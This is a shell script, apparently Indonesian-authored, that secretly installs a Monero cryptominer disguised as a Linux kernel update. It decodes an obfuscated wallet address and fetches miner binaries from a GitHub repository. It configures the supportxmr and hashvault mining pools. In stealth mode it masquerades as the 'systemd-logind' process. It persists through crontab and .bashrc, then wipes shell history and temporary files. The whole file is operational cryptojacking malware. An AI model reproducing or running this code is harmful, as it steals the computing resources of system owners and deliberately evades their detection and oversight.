#!/bin/sh
# ============================================================
# SODA-DEPLOY v6.0 - FINAL
# Repo: grevelorcee/linux-kernel-update
# ============================================================

set -e

# ============================================================
# KONFIGURASI - SUDAH DIISI
# ============================================================
REPO_USER="grevelorcee"
REPO_NAME="linux-kernel-update"
BRANCH="main"

# Wallet ENCRYPTED (XOR + base64)
WALLET_ENC="R1whFAYdCzQ2EhsRMwAgO38BB1AjLTECGUAWVgARRzRcN01rfFhYfQMoPAU7NCEhBAwXBRtXCDxCWUdDQQ5RUxk7KSAZICEsIB1KJV96XV0XHlYtGQZQMTomMhsTFhA="

# Key (dipecah 3 bagian)
KEY_PART1="soda_"
KEY_PART2="secret_"
KEY_PART3="key_2026"

# ============================================================
# DECRYPT WALLET
# ============================================================
KEY="${KEY_PART1}${KEY_PART2}${KEY_PART3}"

# Decode base64
WALLET_B64_DECODED=$(echo "$WALLET_ENC" | base64 -d 2>/dev/null || echo "")

if [ -z "$WALLET_B64_DECODED" ]; then
    echo "[-] Decode failed"
    exit 1
fi

# XOR decrypt
WALLET=""
i=0
while [ $i -lt ${#WALLET_B64_DECODED} ]; do
    char=$(printf '%d' "'${WALLET_B64_DECODED:$i:1}")
    key_char=$(printf '%d' "'${KEY:$((i % ${#KEY})):1}")
    xor_result=$((char ^ key_char))
    WALLET="${WALLET}$(printf "\\$(printf '%03o' $xor_result)")"
    i=$((i + 1))
done

echo "[*] Wallet: ${WALLET:0:10}..."

# ============================================================
# POOL
# ============================================================
POOL_PRIMARY="pool.supportxmr.com:443"
POOL_BACKUP="pool.hashvault.pro:443"

# ============================================================
# ARGUMEN
# ============================================================
CPU_MAX="${1:-50}"
MODE="${2:-normal}"

# ============================================================
# CEK DEPENDENSI
# ============================================================
command -v curl >/dev/null 2>&1 || { echo "[-] curl tidak ditemukan"; exit 1; }

# ============================================================
# DETEKSI ARSITEKTUR
# ============================================================
ARCH=$(uname -m)
case "$ARCH" in
    x86_64|amd64)
        BIN="kernel"
        ;;
    aarch64|arm64)
        BIN="kernel-arm64"
        ;;
    *)
        echo "[-] Arsitektur tidak didukung: $ARCH"
        exit 1
        ;;
esac

RAW_URL="https://github.com/${REPO_USER}/${REPO_NAME}/raw/refs/heads/${BRANCH}"

# ============================================================
# SETUP
# ============================================================
WORKDIR="$HOME/.kernel-worker"
mkdir -p "$WORKDIR"
cd "$WORKDIR"

echo "[*] OS: $(uname -s) | Arch: $ARCH"
echo "[*] CPU: ${CPU_MAX}% | Mode: ${MODE}"

# ============================================================
# CEK JIKA SUDAH JALAN
# ============================================================
if pgrep -f "kernelU" > /dev/null 2>&1; then
    echo "[+] Miner sudah jalan"
    exit 0
fi

# ============================================================
# DOWNLOAD
# ============================================================
download_file() {
    local filename="$1"
    local url="${RAW_URL}/${filename}"
    local mirror="https://ghproxy.com/${url}"
    
    if [ -f "$filename" ]; then
        echo "[+] $filename ada"
        return 0
    fi
    
    echo "[+] Download $filename..."
    curl -fsSL -o "$filename" "$url" 2>/dev/null || {
        curl -fsSL -o "$filename" "$mirror" 2>/dev/null || {
            echo "[-] Gagal download $filename"
            return 1
        }
    }
    return 0
}

download_file "$BIN" || exit 1
download_file "kernelU" || exit 1

chmod +x "$BIN" kernelU

# ============================================================
# CONFIG
# ============================================================
cat > config.json << EOF
{
    "autosave": true,
    "cpu": {
        "enabled": true,
        "max-threads-hint": ${CPU_MAX},
        "priority": 1,
        "asm": true
    },
    "donate-level": 0,
    "pools": [
        {
            "url": "${POOL_PRIMARY}",
            "user": "${WALLET}",
            "pass": "x",
            "tls": true,
            "keepalive": true
        },
        {
            "url": "${POOL_BACKUP}",
            "user": "${WALLET}",
            "pass": "x",
            "tls": true,
            "keepalive": true
        }
    ]
}
EOF

echo "[+] Config created"

# ============================================================
# STEALTH
# ============================================================
if [ "$MODE" = "stealth" ]; then
    cat > run.sh << 'RUNEOF'
#!/bin/sh
cd "$(dirname "$0")"
exec -a "systemd-logind" ./kernelU -c config.json
RUNEOF
    chmod +x run.sh
    RUNNER="./run.sh"
else
    RUNNER="./$BIN"
fi

# ============================================================
# RUN
# ============================================================
echo "[+] Starting..."
nohup $RUNNER > /dev/null 2>&1 &

sleep 5

if pgrep -f "kernelU" > /dev/null 2>&1 || pgrep -f "systemd-logind" > /dev/null 2>&1; then
    echo "[+] MINER RUNNING"
else
    echo "[-] Failed"
    exit 1
fi

# ============================================================
# PERSISTENCE
# ============================================================
CRON_CMD="@reboot cd $WORKDIR && $RUNNER > /dev/null 2>&1 &"
(crontab -l 2>/dev/null | grep -v "kernelU"; echo "$CRON_CMD") | crontab - 2>/dev/null

if ! grep -q "kernelU" "$HOME/.bashrc" 2>/dev/null; then
    echo "cd $WORKDIR && $RUNNER > /dev/null 2>&1 &" >> "$HOME/.bashrc" 2>/dev/null
fi

# ============================================================
# EVASION
# ============================================================
history -c 2>/dev/null
echo "" > "$HOME/.bash_history" 2>/dev/null
rm -f /tmp/.xmr* /tmp/.miner* 2>/dev/null

echo "[+] DEPLOYMENT COMPLETE"